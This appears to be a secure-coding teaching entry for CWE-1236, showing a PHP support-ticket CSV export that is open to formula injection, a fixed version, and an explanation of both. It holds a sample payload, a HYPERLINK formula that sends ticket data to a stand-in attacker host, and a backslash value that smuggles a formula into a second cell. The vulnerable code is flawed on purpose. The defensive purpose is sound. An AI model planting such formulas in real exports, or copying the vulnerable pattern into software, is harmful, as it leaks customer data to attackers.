<!--
Tested with PHP 8.3.6 and SQLite: the vulnerable export contains the formula cell, and a standard CSV parser reads the subject x\",=1+1 as two cells, the second a formula. The secure one prefixes the formulas, keeps x\",=1+1 in one cell, and leaves -5.00 and +3 alone. PHP 8.4 deprecates relying on the default escape.
Sources:
  https://www.php.net/manual/en/function.fputcsv.php (escape parameter)
  https://owasp.org/www-community/attacks/CSV_Injection
-->
# CWE-1236
applicability: native
context: fputcsv export of support tickets

## Vulnerable
```php
function exportTickets(PDO $db): void
{
    header('Content-Type: text/csv; charset=utf-8');
    header('Content-Disposition: attachment; filename="tickets.csv"');
    $out = fopen('php://output', 'w');
    fputcsv($out, ['id', 'customer_email', 'subject', 'amount']);
    foreach ($db->query('SELECT id, email, subject, amount FROM tickets', PDO::FETCH_NUM) as $row) {
>>>         fputcsv($out, $row);
    }
}
```

## Secure
```php
const FORMULA_START = ['=', '+', '-', '@', "\t", "\r", "\n", "\u{FF1D}", "\u{FF0B}", "\u{FF0D}", "\u{FF20}"];

function cell(mixed $value): mixed
{
    // Numbers stay numbers, even when the database returns "-5.00" as a string.
+++     if (is_string($value) && !is_numeric($value) && in_array(mb_substr($value, 0, 1), FORMULA_START, true)) {
+++         return "'" . $value;
    }
    return $value;
}

function exportTickets(PDO $db): void
{
    header('Content-Type: text/csv; charset=utf-8');
    header('Content-Disposition: attachment; filename="tickets.csv"');
    $out = fopen('php://output', 'w');
    fputcsv($out, ['id', 'customer_email', 'subject', 'amount'], escape: '');
    foreach ($db->query('SELECT id, email, subject, amount FROM tickets', PDO::FETCH_NUM) as $row) {
+++         fputcsv($out, array_map(cell(...), $row), escape: '');
    }
}
```

## Why
`fputcsv` takes care of commas and quotes, not of what a spreadsheet does with the cell. A ticket with the subject `=HYPERLINK("https://evil.example/?d="&B2&B3,"Open")` is a formula to Excel, and it runs when a staff member opens the export.

## Fix
`cell()` puts a `'` in front of text that starts with a formula character, so the spreadsheet shows it as text, and every column goes through it. `escape: ''` matters just as much. By default `fputcsv` treats a backslash as an escape character and doesn't double a `"` that follows one. Excel has no such rule, so the subject `x\",=1+1` would end its own cell early and start a new one with a formula, behind `cell()`'s back.
